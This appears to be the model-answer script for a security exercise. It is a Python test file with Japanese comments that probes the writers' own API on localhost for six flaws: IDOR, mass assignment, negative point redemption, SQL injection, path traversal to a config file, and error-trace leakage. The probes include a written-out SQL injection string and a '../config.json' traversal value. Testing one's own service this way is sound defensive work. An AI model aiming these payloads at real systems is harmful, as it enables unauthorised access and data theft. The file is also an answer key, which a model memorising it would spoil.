"""A01-CAP-005-H1 模範解答：自分たちの API を、127.0.0.1 で攻めてみるテスト。成功したら True（危ない）。

env：{"port", "token_a", "token_b", "user_a", "user_b", "sku"}
"""

import http.client
import json


def call(env, method, path, token, body=None, raw=None):
    h = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
    c = http.client.HTTPConnection("127.0.0.1", env["port"], timeout=10)
    try:
        data = raw if raw is not None else (json.dumps(body) if body is not None else None)
        c.request(method, path, body=data, headers=h)
        r = c.getresponse()
        text = r.read().decode("utf-8", "replace")
        try:
            return r.status, json.loads(text), text
        except ValueError:
            return r.status, None, text
    finally:
        c.close()


def points(env, token):
    return call(env, "GET", "/members/me", token)[1]["points"]


def idor(env):
    """A のトークンで、B の会員情報が見えるか（I：情報が漏れる）。"""
    s, b, _ = call(env, "GET", f"/members/{env['user_b']}", env["token_a"])
    return s == 200 and isinstance(b, dict) and b.get("user") == env["user_b"]


def mass_assign(env):
    """ニックネームの変更に、points や role を混ぜて書きかえられるか（T・E：書きかえ・権限を上げる）。"""
    call(env, "PATCH", "/members/me", env["token_a"], {"nickname": "a", "points": 99999, "role": "admin"})
    s, b, _ = call(env, "GET", "/members/me", env["token_a"])
    return b.get("points") == 99999 or b.get("role") == "admin"


def negative_redeem(env):
    """マイナスのポイントを使って、ポイントを増やせるか（T：書きかえ）。"""
    before = points(env, env["token_b"])
    call(env, "POST", "/points/redeem", env["token_b"], {"points": -500})
    return points(env, env["token_b"]) > before


def sqli(env):
    """商品の検索に SQL をまぜて、他人の注文まで見えるか（I）。"""
    mine = call(env, "GET", f"/orders/search?sku={env['sku']}", env["token_a"])[1] or []
    s, b, _ = call(env, "GET", "/orders/search?sku=x%27%20OR%20%271%27%3D%271", env["token_a"])
    return s == 200 and isinstance(b, list) and len(b) > len(mine)


def traversal(env):
    """レシートのファイル名に ../ を入れて、隣の設定ファイルを読めるか（I）。"""
    s, _, text = call(env, "GET", "/receipts?file=../config.json", env["token_a"])
    return s == 200 and "practice-key" in text


def leak(env):
    """壊れた JSON を送ると、サーバーの中身（エラーの全文）が返るか（I）。"""
    s, _, text = call(env, "PATCH", "/members/me", env["token_a"], raw="{not json")
    return "Traceback" in text or "File \"" in text


ATTACKS = {"idor": idor, "mass_assign": mass_assign, "negative_redeem": negative_redeem,
           "sqli": sqli, "traversal": traversal, "leak": leak}
